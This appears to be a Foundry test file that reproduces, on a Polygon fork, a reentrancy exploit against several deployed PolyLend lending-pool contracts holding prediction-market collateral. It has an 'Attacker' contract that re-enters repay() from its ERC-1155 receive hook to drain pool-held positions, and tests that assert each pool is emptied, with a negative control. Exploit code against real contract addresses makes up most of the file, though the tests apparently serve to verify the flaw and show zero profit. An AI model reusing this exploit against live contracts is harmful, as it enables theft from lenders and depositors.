// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function store(address target, bytes32 slot, bytes32 value) external;
    function prank(address msgSender) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function warp(uint256) external;
    function envOr(string calldata, uint256) external returns (uint256);
    function envString(string calldata) external returns (string memory);
}
interface IERC20 { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); }
interface IWCOL is IERC20 { function unwrap(address,uint256) external; }
interface ICTF {
    function balanceOf(address,uint256) external view returns(uint256);
    function setApprovalForAll(address,bool) external;
    function splitPosition(address,bytes32,bytes32,uint256[] calldata,uint256) external;
    function redeemPositions(address,bytes32,bytes32,uint256[] calldata) external;
    function payoutDenominator(bytes32) external view returns(uint256);
    function payoutNumerators(bytes32,uint256) external view returns(uint256);
}
interface IPolyLend {
    function request(uint256,uint256,uint256) external returns(uint256);
    function offer(uint256,uint256,uint256) external returns(uint256);
    function accept(uint256) external returns(uint256);
    function repay(uint256,uint256) external;
    function nextLoanId() external view returns(uint256);
    function loans(uint256) external view returns(address,address,uint256,uint256,uint256,uint256,uint256,uint256,uint256);
}
contract Attacker {
    address constant CTF=0x4D97DCd97eC945f40cF65F87097ACe5EA0476045;
    address constant WCOL=0x3A3BD7bb9528E159577F7C2e685CC81A765002E2;
    address constant USDC=0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;
    address public owner; address public pool; uint256 public pos; bytes32 public cond;
    uint256 public loanId; bool public active; bool public reenter; uint256 public successes;
    constructor(address o,address p,uint256 _pos,bytes32 _c){owner=o;pool=p;pos=_pos;cond=_c;}
    function attack(uint256 c,bool _r) external {
        require(msg.sender==owner); reenter=_r;
        IERC20(WCOL).approve(CTF,type(uint256).max);
        uint256[] memory part=new uint256[](2); part[0]=1; part[1]=2;
        ICTF(CTF).splitPosition(WCOL,bytes32(0),cond,part,c);
        ICTF(CTF).setApprovalForAll(pool,true);
        uint256 rq=IPolyLend(pool).request(pos,c,0);
        uint256 oid=IPolyLend(pool).offer(rq,0,1_000_000_000_000_000_001);
        loanId=IPolyLend(pool).accept(oid); active=true;
        IPolyLend(pool).repay(loanId,block.timestamp); active=false;
    }
    function onERC1155Received(address,address,uint256 id,uint256,bytes calldata) external returns(bytes4){
        if(active && reenter && id==pos){ try IPolyLend(pool).repay(loanId,block.timestamp){successes++;}catch{} }
        return 0xf23a6e61;
    }
    function onERC1155BatchReceived(address,address,uint256[] calldata,uint256[] calldata,bytes calldata) external pure returns(bytes4){return 0xbc197c81;}
    function redeemAndUnwrap() external {
        require(msg.sender==owner);
        uint256[] memory idx=new uint256[](2); idx[0]=1; idx[1]=2;
        ICTF(CTF).redeemPositions(WCOL,bytes32(0),cond,idx);
        uint256 w=IERC20(WCOL).balanceOf(address(this));
        if(w>0) IWCOL(WCOL).unwrap(address(this),w);
        IERC20(USDC).transfer(owner,IERC20(USDC).balanceOf(address(this)));
    }
}
contract PolyLendRecheck {
    Vm constant vm=Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant CTF=0x4D97DCd97eC945f40cF65F87097ACe5EA0476045;
    address constant WCOL=0x3A3BD7bb9528E159577F7C2e685CC81A765002E2;
    address constant USDC=0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;
    address constant V5=0x5a7624fBd9Ee6baF806c0C01E90e52025fE9e4Df;
    address constant V4=0x7C4F0540706b794da456Dc49fc4E76517E2F1281;
    address constant V3=0x4da214E6F0e53d44e6A08D29A67AF0CE0B1f9B7d;
    address constant V2=0xe69C6088516cA18094985FC7f15A0162A9ee9e34;
    address constant V1=0xa08c06A875e25fe58DFF61383be728324ce5554D;
    address constant BORROWER=0x9a90C81fa32D23779197C7CBD88A3328d7eE04dc;
    address constant TXATTACKER=0xA102b434Ce441a3119e146F75ed6276EE1a836D9;
    uint256 constant POS_72DB=51951132517634566572697955276912844023773818911920893197783917005487661706544;
    uint256 constant POS_B872=83427538535882045433046193895358716635912440711215950008389987148550711941418;
    uint256 constant POS_9912=69236923620077691027083946871148646972011131466059644796654161903044970987404;
    uint256 constant POS_F169=109193359842614462649768714123661929746247460686168540872183774378497988296172;
    uint256 constant POS_3011=21742633143463906290569050155826241533067272736897614950488156847949938836455;
    bytes32 constant COND_72DB=0x7ade8b93914ae38b2fc95cba3e6796667b838add5f06ee2dc97b812fbd464c32;
    bytes32 constant COND_F169=0xc1a4830eef6f60d9e0f05ecb5aa81b11d7d361e1a869c0138219840af849a986;
    bytes32 constant COND_9912=0xc6485bb7ea46d7bb89beb9c91e7572ecfc72a6273789496f78bc5e989e4d1638;
    bytes32 constant COND_B872=0x6b47a7cf70261202fa07032e22e694687edc27f35d61963662e3623e8d94a7ac;
    bytes32 constant COND_3011=0xdd22472e552920b8438158ea7238bfadfa4f736aa4cee91a6b86c39ead110917;
    event log_named_uint(string key,uint256 val);
    uint256 PIN;
    function setUp() public {
        PIN=vm.envOr("PIN",uint256(99934018));
        vm.createSelectFork(vm.envString("POLYGON_RPC"), PIN);
    }
    function _setWcol(address who,uint256 amt) internal { vm.store(WCOL,keccak256(abi.encode(who,uint256(3))),bytes32(amt)); }
    function _loan(address p,uint256 id) internal view returns(address b,uint256 pos,uint256 col){ (b,,pos,col,,,,,)=IPolyLend(p).loans(id); }
    function test_state_pin_and_values() public view {
        require(block.number>=99934018,"pin");
        (address b,uint256 pos,uint256 col)=_loan(V5,2);
        require(b==TXATTACKER && pos==POS_F169 && col==400_000_000,"v5 loan2");
        require(ICTF(CTF).payoutNumerators(COND_F169,0)==1 && ICTF(CTF).payoutDenominator(COND_F169)==1,"f169 yes=1");
        require(ICTF(CTF).balanceOf(V5,POS_F169)==0,"v5 drained");
        (b,pos,col)=_loan(V4,4); require(pos==POS_9912 && col==1_000_000,"v4 loan4");
        require(ICTF(CTF).payoutNumerators(COND_9912,0)==0 && ICTF(CTF).balanceOf(V4,POS_9912)==1_000_000,"9912 losing held");
        require(ICTF(CTF).balanceOf(V3,POS_B872)==5_000_000 && ICTF(CTF).balanceOf(V2,POS_B872)==5_000_000,"b872 held");
        require(ICTF(CTF).payoutNumerators(COND_B872,0)==0 && ICTF(CTF).payoutDenominator(COND_B872)==1,"b872 yes=0");
        require(ICTF(CTF).payoutNumerators(COND_3011,0)==1 && ICTF(CTF).payoutDenominator(COND_3011)==1,"3011 yes=1");
        require(ICTF(CTF).balanceOf(V4,POS_3011)==0 && ICTF(CTF).balanceOf(V4,POS_72DB)==0,"v4 winning drained");
        require(ICTF(CTF).payoutNumerators(COND_72DB,0)==1 && ICTF(CTF).payoutDenominator(COND_72DB)==1,"72db yes=1");
        require(ICTF(CTF).balanceOf(V1,POS_72DB)==10_000_000,"v1 frozen 10");
    }
    function test_v4_9912_live_reentrancy_zero_value() public {
        uint256 c=1_000_000;
        Attacker a=new Attacker(address(this),V4,POS_9912,COND_9912);
        _setWcol(address(a),c);
        uint256 beforeB=ICTF(CTF).balanceOf(V4,POS_9912);
        uint256 u0=IERC20(USDC).balanceOf(address(this));
        a.attack(c,true);
        require(beforeB==1_000_000 && ICTF(CTF).balanceOf(V4,POS_9912)==0,"drained");
        require(a.successes()>=1,"nested");
        a.redeemAndUnwrap();
        uint256 gain=IERC20(USDC).balanceOf(address(this))-u0;
        require(gain==c,"only own capital back, zero profit");
        emit log_named_uint("v4_9912_gain_raw",gain);
        emit log_named_uint("v4_9912_nested_successes",a.successes());
    }
    function test_v3_b872_live_reentrancy_zero_value() public {
        uint256 c=1_000_000;
        Attacker a=new Attacker(address(this),V3,POS_B872,COND_B872);
        _setWcol(address(a),c);
        uint256 u0=IERC20(USDC).balanceOf(address(this));
        a.attack(c,true);
        require(ICTF(CTF).balanceOf(V3,POS_B872)==0,"v3 b872 drained");
        require(a.successes()>=1,"nested v3");
        a.redeemAndUnwrap();
        uint256 gain=IERC20(USDC).balanceOf(address(this))-u0;
        require(gain==c,"only own capital back");
        emit log_named_uint("v3_b872_gain_raw",gain);
        emit log_named_uint("v3_b872_nested_successes",a.successes());
    }
    function test_v2_b872_live_reentrancy_zero_value() public {
        uint256 c=1_000_000;
        Attacker a=new Attacker(address(this),V2,POS_B872,COND_B872);
        _setWcol(address(a),c);
        uint256 u0=IERC20(USDC).balanceOf(address(this));
        a.attack(c,true);
        require(ICTF(CTF).balanceOf(V2,POS_B872)==0,"v2 b872 drained");
        require(a.successes()>=1,"nested v2");
        a.redeemAndUnwrap();
        uint256 gain=IERC20(USDC).balanceOf(address(this))-u0;
        require(gain==c,"only own capital back");
        emit log_named_uint("v2_b872_gain_raw",gain);
        emit log_named_uint("v2_b872_nested_successes",a.successes());
    }
    function test_v1_repay_reverts_missing_library() public {
        address lib=0xd9145CCE52D386f254917e481eB44e9943F39138; require(lib.code.length==0,"lib code absent");
        vm.prank(BORROWER);
        (bool ok,bytes memory ret)=V1.call(abi.encodeWithSelector(IPolyLend.repay.selector,uint256(0),block.timestamp));
        require(!ok,"v1 repay must revert");
        require(ICTF(CTF).balanceOf(V1,POS_72DB)==10_000_000,"still frozen");
        emit log_named_uint("v1_repay_reverted_retlen",ret.length);
    }
    function test_negative_control_no_reentrancy() public {
        uint256 c=1_000_000;
        Attacker a=new Attacker(address(this),V4,POS_9912,COND_9912);
        _setWcol(address(a),c);
        uint256 u0=IERC20(USDC).balanceOf(address(this));
        a.attack(c,false);
        require(a.successes()==0,"no nested");
        require(ICTF(CTF).balanceOf(V4,POS_9912)==c,"v4 collateral untouched");
        a.redeemAndUnwrap();
        uint256 gain=IERC20(USDC).balanceOf(address(this))-u0;
        require(gain==c,"own capital only");
    }
}
